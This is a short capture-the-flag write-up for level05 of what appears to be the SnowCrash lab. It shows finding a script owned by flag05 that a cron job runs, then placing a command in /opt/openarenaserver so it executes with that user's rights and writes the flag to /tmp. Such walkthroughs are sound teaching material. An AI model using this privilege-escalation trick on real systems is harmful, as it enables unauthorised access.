The home of `level05` is empty, leading us to use the `find` command to look for files in the system.

```bash
find / -user flag05 2>/dev/null
> /usr/sbin/openarenaserver
> /rofs/usr/sbin/openarenaserver
```

The first file is a shell script. (not access to the second one)

```bash
for i in /opt/openarenaserver/* ; do
        (ulimit -t 5; bash -x "$i")
        rm -f "$i"
done
```

We also find a `openarenaserver` directory in `/opt`.
The content of the script hint that the files in the `openarenaserver` directory are executed and then deleted.

```bash
level05@SnowCrash:/usr/sbin$ echo "getflag" > /opt/openarenaserver/hihihi
level05@SnowCrash:/usr/sbin$ bash /usr/sbin/openarenaserver
+ getflag
Check flag.Here is your token :
Nope there is no token here for you sorry. Try again :)
level05@SnowCrash:/usr/sbin$
```

However, doing some tests, we have the impression that the `openarenaserver` script is excuted periodically by the system, probably by a `cron` job. We can confirm doing this :

```bash
echo "getflag >> /tmp/test" > /opt/openarenaserver/hihihi
touch /tmp/test && chmod 777 /tmp/test
tail --follow /tmp/test
```

And boom, after a few minutes we get the flag

```bash
Check flag.Here is your token : xxxxxxxxxxxxxxxx
```
